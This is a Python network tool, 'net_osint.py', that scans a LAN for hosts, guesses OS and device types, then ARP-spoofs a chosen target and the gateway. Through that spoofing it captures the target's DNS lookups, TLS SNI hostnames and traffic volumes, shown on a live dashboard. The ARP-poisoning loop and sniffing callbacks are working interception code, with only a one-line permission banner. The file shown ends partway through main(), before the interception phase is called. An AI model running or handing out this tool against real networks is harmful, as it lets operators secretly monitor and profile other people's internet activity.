#!/usr/bin/env python3
"""
net_osint.py — Network OSINT Tool
Phase 1: ARP sweep + nmap ping + OS detect + MAC OUI lookup
Phase 2: ARP spoof + packet sniff + DNS capture + SNI extraction + IP intel

Requirements:
    sudo apt install nmap python3-pip -y
    pip3 install scapy rich python-nmap ipwhois requests
Run:
    sudo python3 net_osint.py -i wlan0
"""

import argparse, ipaddress, re, socket, struct, subprocess, sys, threading, time
from collections import defaultdict, deque
from datetime import datetime

for pkg, imp in [("rich","rich"),("scapy","scapy"),("nmap","nmap"),
                 ("ipwhois","ipwhois"),("requests","requests")]:
    try: __import__(imp)
    except ImportError:
        print(f"[!] pip3 install {pkg}"); sys.exit(1)

import nmap, requests
from ipwhois import IPWhois
from scapy.all import (ARP, Ether, IP, TCP, UDP, DNS, DNSQR, DNSRR,
                       Raw, sendp, srp, sniff, conf, get_if_hwaddr)
from rich.console import Console
from rich.table import Table
from rich.live import Live
from rich.panel import Panel
from rich.text import Text
from rich.prompt import Prompt
from rich import box

console        = Console()
lock           = threading.Lock()
dns_lock       = threading.Lock()
mac_lock       = threading.Lock()
dns_cache      = {}
ip_intel_cache = {}
mac_cache      = {}
DNS_TTL        = 300
INTEL_TTL      = 600
MAC_TTL        = 3600
arp_stop_event = threading.Event()

flow_table = defaultdict(lambda: {
    "hostname":"", "port":0, "proto":"",
    "upload":0, "download":0, "last_seen":None,
    "intel":{}, "resolving":False, "sni":"",
})

dns_log      = deque(maxlen=200)
sni_log      = deque(maxlen=200)
ip_to_domain = {}

NOISE_PORTS = {5353,1900,67,68,57621,5355,137,138,139}

# ═════════════════════════════════════════════════════════════════════════════
# MAC LOOKUP
# ═════════════════════════════════════════════════════════════════════════════

OUI_OFFLINE = {
    "28:d0:43": ("Intel Corporation",    "Laptop/PC",      "💻"),
    "72:a9:a6": ("Randomised MAC",       "Android/iOS",    "📱"),
    "96:fe:bc": ("Randomised MAC",       "Android/iOS",    "📱"),
    "5e:9b:37": ("Randomised MAC",       "Android/iOS",    "📱"),
    "b8:27:eb": ("Raspberry Pi Fnd.",    "Raspberry Pi",   "🥧"),
    "dc:a6:32": ("Raspberry Pi Fnd.",    "Raspberry Pi",   "🥧"),
    "3c:22:fb": ("Apple Inc.",           "iPhone/Mac",     "🍎"),
    "a4:c3:f0": ("Apple Inc.",           "iPhone/Mac",     "🍎"),
    "f0:18:98": ("Apple Inc.",           "iPhone/Mac",     "🍎"),
    "d4:6e:5c": ("Samsung Electronics", "Samsung Device", "📱"),
    "f4:f5:d8": ("Google LLC",           "Google Device",  "🔍"),
    "b0:be:76": ("Huawei Technologies",  "Huawei Phone",   "📱"),
    "cc:2d:e0": ("Xiaomi Corporation",   "Xiaomi Phone",   "📱"),
    "00:50:56": ("VMware Inc.",          "Virtual Machine","🖥️"),
    "08:00:27": ("Oracle VirtualBox",    "Virtual Machine","🖥️"),
    "00:0c:29": ("VMware Inc.",          "Virtual Machine","🖥️"),
    "fc:fb:fb": ("Technicolor",          "Router/Modem",   "📡"),
    "00:1a:2b": ("Cisco Systems",        "Network Device", "📡"),
    "00:1e:c9": ("Dell Inc.",            "Laptop/PC",      "💻"),
    "e4:b9:7a": ("ASUSTek Computer",     "ASUS Device",    "💻"),
    "30:9c:23": ("Hewlett Packard",      "HP Device",      "💻"),
    "40:b0:76": ("Motorola Mobility",    "Motorola Phone", "📱"),
    "84:c5:a6": ("LG Electronics",       "LG Device",      "📱"),
    "ec:fa:bc": ("Amazon Technologies",  "Echo/Kindle",    "🔊"),
    "fc:65:de": ("Amazon Technologies",  "Echo/Kindle",    "🔊"),
    "ac:63:be": ("Sony Corporation",     "Sony Device",    "📺"),
    "8c:85:90": ("OnePlus Technology",   "OnePlus Phone",  "📱"),
    "94:65:2d": ("OnePlus Technology",   "OnePlus Phone",  "📱"),
    "00:17:88": ("Signify (Philips Hue)","Smart Light",    "💡"),
}

def is_randomised_mac(mac: str) -> bool:
    try:
        first_octet = int(mac.split(":")[0], 16)
        return bool(first_octet & 0x02)
    except Exception:
        return False

def guess_device_type(vendor: str) -> tuple:
    v = vendor.lower()
    checks = [
        (r"apple",                    "iPhone/Mac/iPad",   "🍎"),
        (r"samsung",                  "Samsung Device",    "📱"),
        (r"huawei",                   "Huawei Device",     "📱"),
        (r"xiaomi|redmi",             "Xiaomi Device",     "📱"),
        (r"oneplus",                  "OnePlus Phone",     "📱"),
        (r"oppo|realme|vivo",         "Android Phone",     "📱"),
        (r"motorola",                 "Motorola Phone",    "📱"),
        (r"lg electron",              "LG Device",         "📱"),
        (r"sony",                     "Sony Device",       "📺"),
        (r"intel",                    "Laptop/PC",         "💻"),
        (r"dell",                     "Dell Laptop/PC",    "💻"),
        (r"hewlett|hp |h\.p\.",       "HP Device",         "💻"),
        (r"asus",                     "ASUS Device",       "💻"),
        (r"lenovo",                   "Lenovo Device",     "💻"),
        (r"acer",                     "Acer Laptop",       "💻"),
        (r"microsoft",                "Microsoft Device",  "💻"),
        (r"raspberry",                "Raspberry Pi",      "🥧"),
        (r"vmware|virtualbox",        "Virtual Machine",   "🖥️"),
        (r"cisco|netgear|tp.link|d.link", "Router/Switch", "📡"),
        (r"amazon|kindle|echo",       "Amazon Device",     "🔊"),
        (r"google|nest",              "Google Device",     "🔍"),
        (r"nintendo",                 "Gaming Console",    "🎮"),
        (r"playstation|xbox",         "Gaming Console",    "🎮"),
    ]
    for pattern, label, emoji in checks:
        if re.search(pattern, v): return label, emoji
    return "Network Device", "🌐"

def mac_lookup_api(mac: str) -> dict:
    clean = mac.upper().replace("-",":").replace(".",":")
    oui   = ":".join(clean.split(":")[:3])
    try:
        r = requests.get(
            f"https://api.macvendors.com/{oui}",
            timeout=4, headers={"User-Agent":"net-osint/1.0"})
        if r.status_code == 200 and r.text.strip():
            vendor = r.text.strip()
            device_type, emoji = guess_device_type(vendor)
            return {"vendor":vendor, "device_type":device_type,
                    "emoji":emoji, "randomised":False, "source":"macvendors.com"}
    except Exception:
        pass
    return {}

def lookup_mac(mac: str) -> dict:
    if not mac or mac == "N/A":
        return {"vendor":"Unknown","device_type":"Unknown",
                "emoji":"❓","randomised":False,"source":"none"}

    if is_randomised_mac(mac):
        return {"vendor":"Randomised MAC","device_type":"Android/iOS 14+",
                "emoji":"📱","randomised":True,"source":"local"}

    clean = mac.upper().replace("-",":").replace(".",":")
    oui   = ":".join(clean.split(":")[:3]).lower()

    now = time.time()
    with mac_lock:
        if oui in mac_cache:
            data, ts = mac_cache[oui]
            if now - ts < MAC_TTL: return data

    if oui in OUI_OFFLINE:
        vendor, device_type, emoji = OUI_OFFLINE[oui]
        result = {"vendor":vendor,"device_type":device_type,
                  "emoji":emoji,"randomised":False,"source":"offline"}
        with mac_lock: mac_cache[oui] = (result, now)
        return result

    result = mac_lookup_api(mac)
    if result:
        with mac_lock: mac_cache[oui] = (result, now)
        return result

    fallback = {"vendor":"Unknown","device_type":"Unknown",
                "emoji":"❓","randomised":False,"source":"unknown"}
    with mac_lock: mac_cache[oui] = (fallback, now)
    return fallback

# ═════════════════════════════════════════════════════════════════════════════
# APP / CATEGORY PATTERNS
# ═════════════════════════════════════════════════════════════════════════════

APP_PATTERNS = [
    (r"whatsapp",                    "WhatsApp",   "green"),
    (r"fbcdn|facebook|fb\.",         "Facebook",   "blue"),
    (r"instagram",                   "Instagram",  "magenta"),
    (r"1e100\.net|google(?!.*play)", "Google",     "cyan"),
    (r"googleapis|gstatic",          "Google API", "cyan"),
    (r"youtube|ytimg|googlevideo",   "YouTube",    "red"),
    (r"microsoft|azure|msft|msedge", "Microsoft",  "blue"),
    (r"office|outlook|live\.com",    "Microsoft",  "blue"),
    (r"apple|icloud|mzstatic",       "Apple",      "white"),
    (r"amazon|amazonaws",            "Amazon/AWS", "yellow"),
    (r"netflix|nflxvideo",           "Netflix",    "red"),
    (r"spotify",                     "Spotify",    "green"),
    (r"twitter|twimg",               "Twitter/X",  "cyan"),
    (r"snapchat",                    "Snapchat",   "yellow"),
    (r"telegram",                    "Telegram",   "cyan"),
    (r"zoom",                        "Zoom",       "blue"),
    (r"tiktok|musical\.ly",          "TikTok",     "white"),
    (r"akamai Youtube-Streaming",                      "Akamai CDN", "dim"),
    (r"cloudflare|1\.1\.1",          "Cloudflare", "yellow"),
    (r"nordvpn|expressvpn|protonvpn|mullvad|surfshark", "VPN", "red"),
]
PORT_APPS = {
    5222:("XMPP/Chat","green"), 5228:("GCM Push","cyan"),
    1935:("RTMP/Stream","red"), 4500:("IPSec VPN","red"),
    500: ("IKE VPN","red"),     3478:("STUN/WebRTC","magenta"),
    51820:("WireGuard","red"),  1194:("OpenVPN","red"),
}
DNS_CATEGORIES = [
    (r"youtube|ytimg|googlevideo",           "🎬 Video"),
    (r"whatsapp|fbcdn|facebook|instagram",   "💬 Social"),
    (r"twitter|twimg|snapchat|tiktok",       "💬 Social"),
    (r"telegram",                            "💬 Social"),
    (r"netflix|spotify|apple|music",         "🎵 Media"),
    (r"google(?!.*apis)|1e100",              "🔍 Search"),
    (r"googleapis|gstatic|android",          "⚙️  System"),
    (r"microsoft|azure|windows|office|bing", "💼 Microsoft"),
    (r"amazon|amazonaws|aws",                "☁️  Cloud"),
    (r"nordvpn|expressvpn|protonvpn|mullvad","🔒 VPN"),
    (r"akamai|cloudflare|fastly|cdn",        "🌐 CDN"),
    (r"apple|icloud|mzstatic",               "🍎 Apple"),
]

def categorise_domain(domain):
    d = domain.lower()
    for pattern, label in DNS_CATEGORIES:
        if re.search(pattern, d): return label
    return "🌍 Other"

def detect_app(hostname, port):
    h = hostname.lower()
    for pattern, label, color in APP_PATTERNS:
        if re.search(pattern, h): return label, color
    if port in PORT_APPS: return PORT_APPS[port]
    if port == 443: return "HTTPS", "yellow"
    if port == 80:  return "HTTP",  "yellow"
    return f":{port}", "dim"

def shorten_hostname(hostname, max_len=26):
    if not hostname: return ""
    h = hostname.rstrip(".")
    if re.match(r"^\d+\.\d+\.\d+\.\d+$", h): return h
    if len(h) <= max_len: return h
    parts = h.split(".")
    if len(parts) >= 3:
        short = f"{parts[-3]}.{parts[-2]}.{parts[-1]}"
        if len(short) <= max_len: return short
        return f"{parts[-2]}.{parts[-1]}"
    return h[:max_len]

def human_bytes(n):
    for u in ("B","KB","MB","GB"):
        if n < 1024: return f"{n:.1f} {u}"
        n /= 1024
    return f"{n:.1f} TB"

# ═════════════════════════════════════════════════════════════════════════════
# IP INTELLIGENCE
# ═════════════════════════════════════════════════════════════════════════════

def is_private(ip):
    try:    return ipaddress.ip_address(ip).is_private
    except: return False

def ipapi_lookup(ip):
    try:
        r = requests.get(
            f"http://ip-api.com/json/{ip}",
            params={"fields":"status,org,isp,country,countryCode,city,proxy,hosting"},
            timeout=4)
        d = r.json()
        if d.get("status") == "success":
            return {"org":d.get("org",""),"isp":d.get("isp",""),
                    "country":d.get("countryCode",""),"city":d.get("city",""),
                    "proxy":d.get("proxy",False),"hosting":d.get("hosting",False),
                    "source":"ip-api"}
    except: pass
    return None

def ipwhois_lookup(ip):
    try:
        result = IPWhois(ip).lookup_rdap(depth=1)
        org = result.get("network",{}).get("name","") or result.get("asn_description","")
        return {"org":org,"isp":result.get("asn_description",""),
                "country":result.get("asn_country_code",""),"city":"",
                "proxy":False,"hosting":False,"source":"ipwhois"}
    except: pass
    return None

def enrich_ip(ip):
    if is_private(ip):
        return {"org":"[LAN]","isp":"","country":"","city":"",
                "proxy":False,"hosting":False,"source":"local"}
    now = time.time()
    if ip in ip_intel_cache:
        data, ts = ip_intel_cache[ip]
        if now - ts < INTEL_TTL: return data
    data = ipapi_lookup(ip) or ipwhois_lookup(ip) or {
        "org":"","isp":"","country":"","city":"",
        "proxy":False,"hosting":False,"source":"none"}
    ip_intel_cache[ip] = (data, now)
    return data

def resolve_hostname(ip):
    now = time.time()
    if ip in dns_cache:
        h, ts = dns_cache[ip]
        if now - ts < DNS_TTL: return h
    if ip in ip_to_domain:
        h = ip_to_domain[ip]; dns_cache[ip] = (h, now); return h
    try:    h = socket.gethostbyaddr(ip)[0]
    except: h = ip
    dns_cache[ip] = (h, now)
    return h

def _enrich_async(flow_key, remote_ip):
    hostname = resolve_hostname(remote_ip)
    intel    = enrich_ip(remote_ip)
    with lock:
        entry = flow_table[flow_key]
        if not entry["sni"]: entry["hostname"] = hostname
        entry["intel"] = intel

# ═════════════════════════════════════════════════════════════════════════════
# NETWORK INFO
# ═════════════════════════════════════════════════════════════════════════════

def get_local_info(iface):
    r = subprocess.run(["ip","-4","addr","show",iface], capture_output=True, text=True)
    local_ip = prefix_len = ""
    for line in r.stdout.splitlines():
        line = line.strip()
        if line.startswith("inet "):
            addr = line.split()[1]; local_ip, prefix_len = addr.split("/"); break
    if not local_ip: raise RuntimeError(f"No IPv4 on {iface}")
    net = ipaddress.IPv4Network(f"{local_ip}/{prefix_len}", strict=False)
    r2  = subprocess.run(["ip","route","show","default"], capture_output=True, text=True)
    gw  = ""
    for line in r2.stdout.splitlines():
        if "default via" in line: gw = line.split()[2]; break
    return local_ip, str(net), gw

# ═════════════════════════════════════════════════════════════════════════════
# DISCOVERY
# ═════════════════════════════════════════════════════════════════════════════

def arp_sweep(subnet, iface):
    console.print("  [dim]ARP sweep...[/dim]", end=" ")
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=subnet)
    ans, _ = srp(pkt, iface=iface, timeout=3, verbose=False)
    results = {rx.psrc: rx.hwsrc for _, rx in ans}
    console.print(f"[green]{len(results)} host(s)[/green]")
    return results

def nmap_ping_sweep(subnet):
    console.print("  [dim]nmap ping sweep...[/dim]", end=" ")
    nm = nmap.PortScanner()
    try: nm.scan(hosts=subnet, arguments="-sn --host-timeout 5s", sudo=True)
    except Exception:
        console.print("[yellow]skipped[/yellow]"); return {}
    results = {}
    for ip in nm.all_hosts():
        if nm[ip].state() == "up":
            names = nm[ip].hostnames()
            results[ip] = names[0]["name"] if names else ""
    console.print(f"[green]{len(results)} host(s)[/green]")
    return results

def nmap_os_scan(ip):
    nm = nmap.PortScanner()
    try: nm.scan(hosts=ip, arguments="-sS -O --osscan-guess --host-timeout 8s -F", sudo=True)
    except: return ("","","","")
    if ip not in nm.all_hosts(): return ("","","","")
    host   = nm[ip]
    names  = host.hostnames()
    name   = names[0]["name"] if names else ""
    mac    = host["addresses"].get("mac","")
    vendor = host["vendor"].get(mac,"") if mac else ""
    os_g   = ""
    if "osmatch" in host and host["osmatch"]:
        best = host["osmatch"][0]
        os_g = f"{best['name']} ({best['accuracy']}%)"
    return (name, os_g, mac, vendor)

def discover_hosts(subnet, iface, local_ip):
    console.print()
    arp_res  = arp_sweep(subnet, iface)
    nmap_res = nmap_ping_sweep(subnet)
    all_ips  = (set(arp_res) | set(nmap_res)) - {local_ip}
    if not all_ips: return []
    console.print(f"  [dim]OS-scanning + MAC lookup on {len(all_ips)} host(s)...[/dim]")
    hosts = []; hlock = threading.Lock()

    def scan_one(ip):
        mac  = arp_res.get(ip, "N/A")
        name, os_g, nm_mac, _ = nmap_os_scan(ip)
        if mac == "N/A" and nm_mac: mac = nm_mac
        hostname = name or nmap_res.get(ip,"") or resolve_hostname(ip)
        mac_data = lookup_mac(mac)
        with hlock:
            hosts.append({
                "ip": ip, "mac": mac, "hostname": hostname,
                "vendor":      mac_data.get("vendor","—"),
                "device_type": mac_data.get("device_type","—"),
                "emoji":       mac_data.get("emoji",""),
                "randomised":  mac_data.get("randomised", False),
                "os":          os_g or "—",
            })

    threads = [threading.Thread(target=scan_one, args=(ip,), daemon=True) for ip in all_ips]
    for t in threads: t.start()
    for t in threads: t.join(timeout=20)
    hosts.sort(key=lambda h: int(h["ip"].split(".")[-1]))
    return hosts

def print_hosts_table(hosts, local_ip, gateway):
    tbl = Table(
        title="[bold green]  Live Hosts[/bold green]",
        box=box.SIMPLE_HEAVY, header_style="bold green", expand=False)
    tbl.add_column("#",           style="dim",     width=3,  justify="right")
    tbl.add_column("IP Address",  style="cyan",    min_width=15)
    tbl.add_column("MAC",         style="yellow",  min_width=18)
    tbl.add_column("Manufacturer",style="white",   min_width=22)
    tbl.add_column("Device Type", style="green",   min_width=18)
    tbl.add_column("OS Guess",    style="magenta", min_width=26)
    tbl.add_column("Role",        style="bold",    min_width=8)

    for idx, h in enumerate(hosts, 1):
        if   h["ip"] == local_ip: role = Text("YOU",     style="bold green")
        elif h["ip"] == gateway:  role = Text("GATEWAY", style="bold yellow")
        else:                     role = Text("device",  style="dim cyan")

        if h.get("randomised"):
            vendor_cell = Text("Randomised MAC", style="yellow")
            device_cell = Text("📱 Android/iOS (privacy)", style="dim")
        else:
            vendor_cell = Text(h["vendor"])
            device_cell = Text(f"{h['emoji']} {h['device_type']}")

        tbl.add_row(str(idx), h["ip"], h["mac"],
                    vendor_cell, device_cell, h["os"], role)

    console.print(tbl)
    console.print("  [dim]Randomised MAC = Android 10+ / iOS 14+ / Windows 10+ privacy feature.[/dim]\n")

# ═════════════════════════════════════════════════════════════════════════════
# ARP SPOOF
# ═════════════════════════════════════════════════════════════════════════════

def enable_ip_forwarding():
    subprocess.run(["sysctl","-w","net.ipv4.ip_forward=1"], capture_output=True)
def disable_ip_forwarding():
    subprocess.run(["sysctl","-w","net.ipv4.ip_forward=0"], capture_output=True)

def get_mac(ip, iface):
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    ans, _ = srp(pkt, iface=iface, timeout=3, verbose=False)
    return ans[0][1].hwsrc if ans else ""

def arp_spoof_loop(target_ip, gateway_ip, iface):
    our_mac     = get_if_hwaddr(iface)
    target_mac  = get_mac(target_ip,  iface)
    gateway_mac = get_mac(gateway_ip, iface)
    if not target_mac:
        console.print(f"  [red]Cannot resolve MAC for {target_ip}[/red]"); return
    if not gateway_mac:
        console.print(f"  [red]Cannot resolve MAC for gateway {gateway_ip}[/red]"); return
    console.print(f"  [dim]Poisoning [cyan]{target_ip}[/cyan] <-> [cyan]{gateway_ip}[/cyan][/dim]")
    pkt_t = (Ether(dst=target_mac,  src=our_mac) /
             ARP(op=2, pdst=target_ip,  hwdst=target_mac,  psrc=gateway_ip, hwsrc=our_mac))
    pkt_g = (Ether(dst=gateway_mac, src=our_mac) /
             ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip,  hwsrc=our_mac))
    while not arp_stop_event.is_set():
        sendp(pkt_t, iface=iface, verbose=False)
        sendp(pkt_g, iface=iface, verbose=False)
        time.sleep(1.5)
    sendp(Ether(dst=target_mac,  src=gateway_mac) /
          ARP(op=2, pdst=target_ip,  hwdst=target_mac,  psrc=gateway_ip, hwsrc=gateway_mac),
          count=5, iface=iface, verbose=False)
    sendp(Ether(dst=gateway_mac, src=target_mac) /
          ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip,  hwsrc=target_mac),
          count=5, iface=iface, verbose=False)
    console.print(f"  [yellow]ARP restored for {target_ip}[/yellow]")

# ═════════════════════════════════════════════════════════════════════════════
# SNI EXTRACTION
# ═════════════════════════════════════════════════════════════════════════════

def extract_sni(payload):
    try:
        if len(payload) < 5: return ""
        if payload[0] != 0x16 or payload[5] != 0x01: return ""
        pos = 5 + 4 + 2 + 32
        if pos >= len(payload): return ""
        session_id_len = payload[pos]; pos += 1 + session_id_len
        if pos + 2 > len(payload): return ""
        cs_len = struct.unpack("!H", payload[pos:pos+2])[0]; pos += 2 + cs_len
        if pos >= len(payload): return ""
        comp_len = payload[pos]; pos += 1 + comp_len
        if pos + 2 > len(payload): return ""
        ext_total = struct.unpack("!H", payload[pos:pos+2])[0]; pos += 2
        ext_end   = pos + ext_total
        while pos + 4 <= ext_end and pos + 4 <= len(payload):
            ext_type = struct.unpack("!H", payload[pos:pos+2])[0]
            ext_len  = struct.unpack("!H", payload[pos+2:pos+4])[0]; pos += 4
            if ext_type == 0x0000:
                if pos + 5 > len(payload): return ""
                sni_name_len = struct.unpack("!H", payload[pos+3:pos+5])[0]
                return payload[pos+5:pos+5+sni_name_len].decode("utf-8", errors="ignore")
            pos += ext_len
    except: pass
    return ""

def process_sni(pkt, target_ips, local_ip):
    if not (pkt.haslayer(IP) and pkt.haslayer(TCP) and pkt.haslayer(Raw)): return
    src = pkt[IP].src; dst = pkt[IP].dst
    if src not in target_ips and dst not in target_ips: return
    if src == local_ip or dst == local_ip: return
    if 443 not in (pkt[TCP].dport, pkt[TCP].sport) and \
       8443 not in (pkt[TCP].dport, pkt[TCP].sport): return
    sni = extract_sni(bytes(pkt[Raw].load))
    if not sni: return
    device    = src if src in target_ips else dst
    remote_ip = dst if src in target_ips else src
    now       = datetime.now().strftime("%H:%M:%S")
    with lock:
        ip_to_domain[remote_ip] = sni
        for key, entry in flow_table.items():
            if key[1] == remote_ip and not entry["sni"]:
                entry["sni"] = sni; entry["hostname"] = sni
    app, _ = detect_app(sni, 443)
    with dns_lock:
        if not any(e["query"] == sni and e["device"] == device for e in sni_log):
            sni_log.appendleft({"time":now,"device":device,"query":sni,
                                 "remote_ip":remote_ip,"app":app,
                                 "category":categorise_domain(sni)})

# ═════════════════════════════════════════════════════════════════════════════
# PACKET CALLBACK
# ═════════════════════════════════════════════════════════════════════════════

def parse_dns_pkt(pkt, target_ips):
    if not (pkt.haslayer(DNS) and pkt.haslayer(IP)): return
    src = pkt[IP].src; dst = pkt[IP].dst
    if src not in target_ips and dst not in target_ips: return
    device = src if src in target_ips else dst
    dns    = pkt[DNS]; now = datetime.now().strftime("%H:%M:%S")

    if dns.qr == 0 and dns.qdcount > 0:
        try:
            query = dns[DNSQR].qname.decode().rstrip(".")
            qtype = {1:"A",28:"AAAA",5:"CNAME",15:"MX",16:"TXT"}.get(
                        dns[DNSQR].qtype, str(dns[DNSQR].qtype))
            if query and not query.startswith("_"):
                with dns_lock:
                    dns_log.appendleft({"time":now,"device":device,"query":query,
                                         "qtype":qtype,"answer":"",
                                         "category":categorise_domain(query)})
        except: pass

    if dns.qr == 1 and dns.ancount > 0:
        try:
            query = dns[DNSQR].qname.decode().rstrip(".")
            answers = []
            rr = dns[DNSRR]
            while rr:
                if rr.type == 1:
                    ip = str(rr.rdata); dom = rr.rrname.decode().rstrip(".")
                    answers.append(ip)
                    with lock: ip_to_domain[ip] = dom
                try:    rr = rr.payload
                except: break
                if not rr.haslayer(DNSRR): break
            if answers:
                with dns_lock:
                    for e in dns_log:
                        if e["query"] == query and not e["answer"]:
                            e["answer"] = ", ".join(answers[:3]); break
        except: pass

def packet_callback(pkt, target_ips, local_ip):
    if pkt.haslayer(DNS): parse_dns_pkt(pkt, target_ips)
    if pkt.haslayer(TCP) and pkt.haslayer(Raw): process_sni(pkt, target_ips, local_ip)
    if not pkt.haslayer(IP): return
    src, dst, size = pkt[IP].src, pkt[IP].dst, len(pkt)
    if src not in target_ips and dst not in target_ips: return
    if src == local_ip or dst == local_ip: return
    if pkt.haslayer(TCP):
        proto = "TCP"; port = pkt[TCP].dport if src in target_ips else pkt[TCP].sport
    elif pkt.haslayer(UDP):
        proto = "UDP"; port = pkt[UDP].dport if src in target_ips else pkt[UDP].sport
    else: return
    if port in (NOISE_PORTS - {53}): return
    if (dst.startswith("224.") or dst.startswith("239.")
            or dst.endswith(".255") or dst == "255.255.255.255"): return
    if src in target_ips: local_dev, remote_ip, direction = src, dst, "upload"
    else:                 local_dev, remote_ip, direction = dst, src, "download"
    flow_key = (local_dev, remote_ip, port)
    with lock:
        entry = flow_table[flow_key]
        if not entry["hostname"] and not entry["resolving"]:
            entry["resolving"] = True
            threading.Thread(target=_enrich_async,
                             args=(flow_key, remote_ip), daemon=True).start()
        if direction == "upload": entry["upload"]   += size
        else:                     entry["download"] += size
        entry["port"]      = port; entry["proto"]     = proto
        entry["last_seen"] = datetime.now().strftime("%H:%M:%S")

# ═════════════════════════════════════════════════════════════════════════════
# DASHBOARD
# ═════════════════════════════════════════════════════════════════════════════

def build_traffic_table(target_ips, start_time):
    mins, secs = divmod(int(time.time() - start_time), 60)
    tbl = Table(
        title=(f"[bold green] Traffic[/bold green]  "
               f"[dim]target: [cyan]{', '.join(sorted(target_ips))}[/cyan]  "
               f"elapsed: {mins:02d}:{secs:02d}  Ctrl+C to stop[/dim]"),
        box=box.SIMPLE_HEAVY, show_header=True, header_style="bold", expand=True)
    tbl.add_column("Device",     style="cyan",   no_wrap=True, min_width=15)
    tbl.add_column("App",        no_wrap=True,   min_width=12)
    tbl.add_column("SNI / Host", style="white",  no_wrap=True, min_width=24)
    tbl.add_column("Org / ISP",  style="yellow", no_wrap=True, min_width=20)
    tbl.add_column("CC",         style="dim",    no_wrap=True, width=4)
    tbl.add_column("Flags",      no_wrap=True,   width=10)
    tbl.add_column("↑ Upload",   style="green",  no_wrap=True, min_width=8, justify="right")
    tbl.add_column("↓ Download", style="blue",   no_wrap=True, min_width=8, justify="right")
    tbl.add_column("Direction",  no_wrap=True,   min_width=10)
    tbl.add_column("Last seen",  style="dim",    no_wrap=True, min_width=8)

    with lock:
        rows = sorted(flow_table.items(),
                      key=lambda r: r[1]["upload"]+r[1]["download"], reverse=True)
    shown = 0
    for (local_dev, remote_ip, port), entry in rows:
        if entry["upload"] + entry["download"] < 100: continue
        if shown >= 30: break
        sni      = entry.get("sni","")
        hostname = sni or entry["hostname"] or remote_ip
        intel    = entry.get("intel",{})
        app, ac  = detect_app(hostname, port)
        short    = shorten_hostname(hostname)
        host_cell = (Text("🔒 ", style="green") + Text(short, style="white")
                     if sni else
                     Text(short if hostname != remote_ip else "resolving…",
                          style="dim" if hostname == remote_ip else "white"))
        org = intel.get("org","") or intel.get("isp","") or ""
        if len(org) > 22: org = org[:20] + "…"
        flags = []
        if intel.get("proxy"):            flags.append(Text("PROXY","bold red"))
        if intel.get("hosting"):          flags.append(Text("CDN","yellow"))
        if port in (500,4500,1194,51820): flags.append(Text("VPN","bold red"))
        flags_cell = Text(" ").join(flags) if flags else Text("—","dim")
        if   entry["upload"]>0 and entry["download"]>0: dir_t = Text("↑↓ both",    "magenta")
        elif entry["upload"]>entry["download"]:          dir_t = Text("↑ uploading","green")
        else:                                            dir_t = Text("↓ download", "blue")
        tbl.add_row(local_dev, Text(app,style=ac), host_cell,
                    org or Text("…","dim"), intel.get("country",""), flags_cell,
                    human_bytes(entry["upload"]), human_bytes(entry["download"]),
                    dir_t, entry["last_seen"] or "—")
        shown += 1
    if shown == 0:
        tbl.add_row("[dim]waiting for traffic…[/dim]","","","","","","","","","")
    return tbl

def build_sni_table():
    tbl = Table(
        title="[bold green] SNI Log[/bold green]  "
              "[dim](TLS hostnames extracted from handshake — no decryption)[/dim]",
        box=box.SIMPLE_HEAVY, show_header=True, header_style="bold green", expand=True)
    tbl.add_column("Time",      style="dim",   width=8,  no_wrap=True)
    tbl.add_column("Device",    style="cyan",  min_width=15, no_wrap=True)
    tbl.add_column("Category",  min_width=12,  no_wrap=True)
    tbl.add_column("🔒 SNI hostname", style="white", min_width=32)
    tbl.add_column("App",       min_width=12,  no_wrap=True)
    tbl.add_column("Server IP", style="dim",   min_width=15, no_wrap=True)
    with dns_lock: entries = list(sni_log)[:15]
    if not entries:
        tbl.add_row("—","—","—","[dim]no TLS connections yet[/dim]","—","—")
        return tbl
    for e in entries:
        app, ac = detect_app(e["query"], 443)
        tbl.add_row(e["time"], e["device"], e.get("category",""),
                    e["query"], Text(app,style=ac), e.get("remote_ip",""))
    return tbl

def build_dns_table():
    tbl = Table(
        title="[bold magenta] DNS Queries[/bold magenta]  "
              "[dim](what the device is looking up)[/dim]",
        box=box.SIMPLE_HEAVY, show_header=True, header_style="bold magenta", expand=True)
    tbl.add_column("Time",     style="dim",   width=8,  no_wrap=True)
    tbl.add_column("Device",   style="cyan",  min_width=15, no_wrap=True)
    tbl.add_column("Category", min_width=12,  no_wrap=True)
    tbl.add_column("Domain",   style="white", min_width=28, no_wrap=True)
    tbl.add_column("Type",     style="dim",   width=6,  no_wrap=True)
    tbl.add_column("Resolved", style="green", min_width=15)
    with dns_lock: entries = list(dns_log)[:12]
    if not entries:
        tbl.add_row("—","—","—","[dim]no DNS queries yet[/dim]","—","—")
        return tbl
    for e in entries:
        tbl.add_row(e["time"], e["device"], e.get("category",""),
                    e["query"], e["qtype"],
                    e["answer"] or Text("pending…","dim"))
    return tbl

def build_combined(target_ips, start_time):
    from rich.console import Group
    return Group(
        build_traffic_table(target_ips, start_time),
        build_sni_table(),
        build_dns_table(),
    )

# ═════════════════════════════════════════════════════════════════════════════
# MAIN
# ═════════════════════════════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("-i","--iface", default="wlan0")
    args = parser.parse_args()
    conf.verb = 0

    console.print(Panel.fit(
        "[bold green]NET OSINT TOOL[/bold green]\n"
        "[dim]Phase 1: ARP sweep + nmap + OS detect + MAC lookup\n"
        "Phase 2: ARP spoof + traffic + DNS + SNI + IP intel[/dim]",
        border_style="green"))
    console.print("[yellow]  Use only on networks you own or have permission to test.[/yellow]\n")

    try:
        local_ip, subnet_cidr, gateway = get_local_info(args.iface)
    except Exception as e:
        console.print(f"[red]{e}[/red]"); sys.exit(1)

    console.print(f"  Interface : [cyan]{args.iface}[/cyan]")
    console.print(f"  Local IP  : [cyan]{local_ip}[/cyan]")
    console.print(f"  Subnet    : [cyan]{subnet_cidr}[/cyan]")
    console.print(f"  Gateway   : [cyan]{gateway}[/cyan]")

    hosts = discover_hosts(subnet_cidr, args.iface, local_ip)
    our_mac = get_if_hwaddr(args.iface)
    if not any(h["ip"] == local_ip for h in hosts):
        md = lookup_mac(our_mac)
        hosts.append({"ip":local_ip,"mac":our_mac,"hostname":"kali",
                      "vendor":md.get("vendor","Intel"),
                      "device_type":"Kali Linux","emoji":"💻",
                      "randomised":False,"os":"Kali Linux"})
